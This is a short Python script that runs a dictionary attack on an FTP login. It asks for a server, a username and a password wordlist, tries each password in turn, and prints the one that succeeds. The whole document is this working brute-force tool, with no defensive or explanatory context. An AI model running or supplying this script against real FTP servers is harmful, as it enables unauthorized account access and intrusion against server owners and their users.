import ftplib

server = input("FTP Server: ").strip()
user = input("Username: ")
passwordlist = input("Path to Password List > ")

try:
    with open(passwordlist, 'r') as pw:
        for word in pw:
            word = word.strip('\r\n')
            try:
                ftp = ftplib.FTP(server)
                ftp.login(user, word)
                print("Success! The password is " + word)
                break
            except ftplib.error_perm as exc:
                print('Still trying...', exc)
except Exception as exc:
    print('Wordlist error: ', exc)
